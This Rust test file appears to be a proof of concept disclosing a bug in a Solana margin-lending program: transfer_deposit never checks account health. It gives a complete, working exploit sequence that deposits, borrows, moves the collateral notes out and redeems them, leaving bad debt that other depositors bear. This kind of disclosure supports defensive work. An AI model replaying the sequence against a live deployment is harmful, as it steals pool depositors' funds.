// PROOF OF CONCEPT: Missing verify_healthy() in transfer_deposit
//
// Vulnerability: programs/margin/src/instructions/positions/transfer_deposit.rs
//                transfer_deposit_handler() does not call verify_healthy() after
//                moving a collateral position out of the margin account.
//
// Attack summary:
//   1. Attacker deposits USDC → receives deposit notes as collateral in margin account
//   2. Attacker borrows USDC via adapter_invoke → health check passes (notes cover loan)
//   3. Attacker calls transfer_deposit on the deposit notes → no health check runs!
//   4. Attacker redeems deposit notes directly at the pool (wallet as depositor)
//   5. Net result: attacker has original deposit + borrowed funds; uncollateralized loan
//      remains and is borne by other pool depositors.

use anchor_spl::associated_token::get_associated_token_address_with_program_id;
use anchor_spl::token_2022::ID as TOKEN_2022_ID;
use glow_margin_sdk::{
    ix_builder::MarginPoolIxBuilder,
    solana::transaction::{InverseSendTransactionBuilder, WithSigner},
};
use glow_program_common::{oracle::pyth_feed_ids::*, token_change::TokenChange};
use hosted_tests::{
    margin_test_context_minimal,
    setup_helper::{borrow_and_dispatch, setup_token, setup_user},
};
use solana_sdk::native_token::LAMPORTS_PER_SOL;
use solana_sdk::signature::Signer;

const ONE_USDC: u64 = 1_000_000;
const ONE_TSOL: u64 = LAMPORTS_PER_SOL;

#[tokio::test]
async fn poc_transfer_deposit_drain_collateral_with_active_loan() -> anyhow::Result<()> {
    // ── Environment setup ────────────────────────────────────────────────────
    // Use minimal context (builtin programs only) so test runs without anchor build / .so files.
    let ctx = margin_test_context_minimal!();

    let (usdc, usdc_oracle) = setup_token(
        &ctx, 6, 100, 400, 1.0, false, usdc_usd(), Default::default(),
    )
    .await?;

    // TSOL is used as extra collateral so the initial borrow health check passes.
    let (tsol, tsol_oracle) = setup_token(
        &ctx, 9, 95, 400, 100.0, false, sol_usd(), Default::default(),
    )
    .await?;

    // ── Victim LP: deposits 100,000 USDC ────────────────────────────────────
    // This is the liquidity the attacker will steal.
    let victim_deposit = 100_000 * ONE_USDC;
    let victim = setup_user(&ctx, vec![(usdc, victim_deposit, 0)], Default::default()).await?;
    victim.deposit(usdc, usdc_oracle, victim_deposit).await.unwrap();

    println!("[setup] Victim deposited {} USDC into pool", victim_deposit / ONE_USDC);

    // ── Attacker: deposits 10,000 USDC + 10 TSOL as collateral ──────────────
    let attacker_usdc_start = 10_000 * ONE_USDC;
    let attacker_tsol_start = 10 * ONE_TSOL;

    let mut attacker = setup_user(
        &ctx,
        vec![
            (usdc, attacker_usdc_start, 0),
            (tsol, attacker_tsol_start, 0),
        ],
        Default::default(),
    )
    .await?;

    attacker
        .deposit(usdc, usdc_oracle, attacker_usdc_start)
        .await
        .unwrap();
    attacker
        .deposit(tsol, tsol_oracle, attacker_tsol_start)
        .await
        .unwrap();

    // Record the attacker's wallet USDC ATA for later comparison.
    // (create it now so the address is stable)
    let attacker_usdc_wallet_ata = attacker.token_account(usdc).await.unwrap();

    println!(
        "[setup] Attacker deposited {} USDC + {} TSOL as collateral",
        attacker_usdc_start / ONE_USDC,
        attacker_tsol_start / ONE_TSOL,
    );

    // Confirm attacker is currently healthy.
    attacker.user.verify_healthy().await.unwrap();
    println!("[1] Attacker margin account is healthy");

    // ── Step 2: Borrow 5,000 USDC via adapter_invoke ─────────────────────────
    // adapter_invoke runs verify_healthy() at the end — this passes because
    // the borrow also mints deposit notes (self-collateralised borrow pattern).
    let borrow_amount = 5_000 * ONE_USDC;
    borrow_and_dispatch(&ctx, &attacker, usdc, usdc_oracle, borrow_amount).await;

    println!(
        "[2] Attacker borrowed {} USDC via adapter_invoke (health check PASSED)",
        borrow_amount / ONE_USDC,
    );

    // At this point the margin account has:
    //   deposit notes: original 10,000 + borrow 5,000 = 15,000 USDC-worth
    //   loan notes   : 5,000 USDC-worth
    // Health: collateral 15,000 > liability 5,000 → healthy ✓

    // ── Step 3: ATTACK — drain deposit notes via transfer_deposit ─────────────
    // transfer_deposit allows the margin account owner to move a registered
    // position (token account) to an external address.  It checks the
    // DENY_TRANSFERS constraint but NEVER calls verify_healthy().

    // Derive the pool's deposit note mint (Token-2022).
    let pool_ix = MarginPoolIxBuilder::new(ctx.airspace_details.address, usdc);
    let deposit_note_mint_info = pool_ix.pool_deposit_mint_info(); // MintInfo (Token-2022)

    // The margin account's ATA for deposit notes.
    let margin_account_addr = *attacker.user.address();
    let margin_notes_ata = get_associated_token_address_with_program_id(
        &margin_account_addr,
        &pool_ix.deposit_note_mint,
        &TOKEN_2022_ID,
    );

    // Attacker's personal ATA for deposit notes (destination after drain).
    let attacker_wallet_pk = *attacker.user.owner();
    let attacker_notes_ata = get_associated_token_address_with_program_id(
        &attacker_wallet_pk,
        &pool_ix.deposit_note_mint,
        &TOKEN_2022_ID,
    );

    // Read how many deposit notes are currently in the margin account.
    let notes_before_drain = ctx.tokens().get_balance(&margin_notes_ata).await?;
    println!(
        "[3] Margin account holds {} deposit note units — about to drain",
        notes_before_drain,
    );
    assert!(notes_before_drain > 0, "margin account must have deposit notes");

    // The destination ATA must exist before the transfer.  Create the attacker's
    // personal Token-2022 ATA for deposit notes in the same condensed transaction.
    let create_attacker_notes_ata_ix = anchor_spl::associated_token::spl_associated_token_account::instruction::create_associated_token_account_idempotent(
        &ctx.payer().pubkey(),      // fee payer
        &attacker_wallet_pk,        // ATA owner
        &pool_ix.deposit_note_mint, // deposit note mint (Token-2022)
        &TOKEN_2022_ID,
    );

    // Build the transfer_deposit transaction via the lower-level tx builder so we
    // can bundle it with the ATA-creation instruction above.
    //
    // source       = margin account's registered deposit-notes position (ATA)
    // destination  = attacker's personal ATA (outside the margin system)
    // source_owner = margin_account_addr (unused on the margin→external path; the
    //                actual CPI authority is the margin PDA via signer seeds)
    //
    // CRITICAL: transfer_deposit_handler returns Ok(()) without calling verify_healthy().
    // After this call the margin account has zero collateral but a live 5,000-USDC loan.
    let transfer_deposit_tx = attacker
        .user
        .tx
        .transfer_deposit(
            deposit_note_mint_info,  // token being moved = deposit notes (Token-2022)
            margin_account_addr,     // source_owner (unused in this path)
            margin_notes_ata,        // source: margin account's deposit notes ATA
            attacker_notes_ata,      // destination: attacker's personal ATA
            notes_before_drain,      // amount: drain everything
        )
        .await?;

    // Send: create attacker's notes ATA first, then transfer_deposit.
    vec![
        create_attacker_notes_ata_ix.into(),
        transfer_deposit_tx,
    ]
    .send_and_confirm_condensed_in_order(&ctx.rpc())
    .await
    .expect("transfer_deposit must succeed — no health check guards this path");

    println!("[3] transfer_deposit succeeded — no verify_healthy() was called!");
    println!(
        "    Margin account now has 0 deposit notes but still has a {} USDC loan",
        borrow_amount / ONE_USDC,
    );

    // Verify the drain.
    let notes_in_margin_after = ctx.tokens().get_balance(&margin_notes_ata).await?;
    let notes_in_wallet_after = ctx.tokens().get_balance(&attacker_notes_ata).await?;
    assert_eq!(0, notes_in_margin_after, "margin deposit notes must be zero");
    assert_eq!(
        notes_before_drain, notes_in_wallet_after,
        "attacker wallet must hold all deposit notes"
    );

    // ── Step 4: Confirm margin account is now unhealthy ───────────────────────
    // No health check ran during transfer_deposit, so this state was created silently.
    attacker.user.verify_unhealthy().await.unwrap();
    println!("[4] CONFIRMED: margin account is UNHEALTHY (liabilities > collateral)");
    println!("    This was created without any liquidation or admin action.");

    // ── Step 5: Redeem deposit notes directly at the pool ─────────────────────
    // The attacker's wallet now owns the deposit notes.  pool::withdraw accepts
    // any signer as depositor so long as they own the source (deposit-notes) account.
    // We sign with the attacker's wallet keypair directly — no margin program involved.
    let withdraw_ix = pool_ix.withdraw(
        attacker_wallet_pk,      // depositor = attacker wallet (must sign)
        attacker_notes_ata,      // source: attacker's personal deposit-notes ATA
        attacker_usdc_wallet_ata, // destination: attacker's USDC wallet ATA
        TokenChange::set_source(0), // redeem all notes
    );

    // Sign with the attacker's wallet keypair and send.
    // ctx.rpc() payer covers the fee; attacker.user.signer is the depositor signer.
    // Create attacker's USDC ATA if not already there (the Withdraw context requires it).
    let create_attacker_usdc_ata_ix = anchor_spl::associated_token::spl_associated_token_account::instruction::create_associated_token_account_idempotent(
        &ctx.payer().pubkey(),
        &attacker_wallet_pk,
        &usdc.address,
        &usdc.token_program(),
    );

    vec![
        create_attacker_usdc_ata_ix.into(),
        withdraw_ix.with_signer(&attacker.user.signer),
    ]
    .send_and_confirm_condensed_in_order(&ctx.rpc())
    .await
    .expect("direct pool withdraw must succeed — attacker holds the deposit notes");

    println!("[5] Direct pool withdraw succeeded — deposit notes redeemed for USDC");

    // ── Step 6: Accounting ───────────────────────────────────────────────────
    let attacker_usdc_end = ctx.tokens().get_balance(&attacker_usdc_wallet_ata).await?;

    println!("\n========== EXPLOIT RESULT ==========");
    println!(
        "Attacker started with : {:>10} USDC",
        attacker_usdc_start / ONE_USDC
    );
    println!(
        "Attacker ended with   : {:>10} USDC",
        attacker_usdc_end / ONE_USDC
    );
    println!(
        "Net profit (stolen)   : {:>10} USDC",
        (attacker_usdc_end as i64 - attacker_usdc_start as i64) / ONE_USDC as i64
    );
    println!(
        "Bad debt left in pool : {:>10} USDC (the uncollateralised loan)",
        borrow_amount / ONE_USDC
    );
    println!("=====================================\n");

    // Attacker must have recovered their original deposit PLUS the borrowed amount.
    assert!(
        attacker_usdc_end >= attacker_usdc_start + borrow_amount,
        "exploit should yield at minimum: initial ({}) + borrowed ({}) = {} USDC, got {}",
        attacker_usdc_start / ONE_USDC,
        borrow_amount / ONE_USDC,
        (attacker_usdc_start + borrow_amount) / ONE_USDC,
        attacker_usdc_end / ONE_USDC,
    );

    // Pool must still carry the uncollateralised loan.
    let usdc_pool = ctx.margin_client().get_pool(usdc).await?;
    assert!(
        usdc_pool.loan_notes > 0,
        "pool must still show outstanding loan notes for the attacker's unpayable loan"
    );

    println!(
        "[!] CRITICAL: {} USDC stolen from pool depositors",
        borrow_amount / ONE_USDC
    );
    println!(
        "[!] Pool has {} uncollateralised loan_notes that can never be repaid",
        usdc_pool.loan_notes
    );

    Ok(())
}
